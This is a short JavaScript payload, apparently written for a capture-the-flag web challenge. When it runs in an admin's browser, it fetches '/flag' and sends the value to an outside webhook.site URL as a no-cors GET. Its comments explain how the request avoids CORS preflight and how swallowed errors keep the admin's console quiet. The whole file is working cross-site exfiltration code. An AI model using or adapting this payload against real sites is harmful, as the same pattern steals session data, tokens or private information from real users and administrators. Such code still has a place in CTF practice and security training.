const EXFIL_URL = "https://webhook.site/48e59ebd-5ec7-4632-af19-d9cf2866bb2e";
 
(async function () {
    try {
        const res = await fetch('/flag');
        const data = await res.json(); // { flag: "VALV{...}" }
 
        // Exfil as a plain GET - counts as a CORS "simple request", so no
        // preflight, no special headers needed on the receiving end.
        const url = EXFIL_URL + "?flag=" + encodeURIComponent(data.flag);
        fetch(url, { mode: 'no-cors' }); // no-cors: we don't need to read the
                                          // response, just fire the request
    } catch (e) {
        // Swallow errors - a thrown exception here would just show up as
        // console noise in the admin's tab, nothing to report back on.
    }
})();
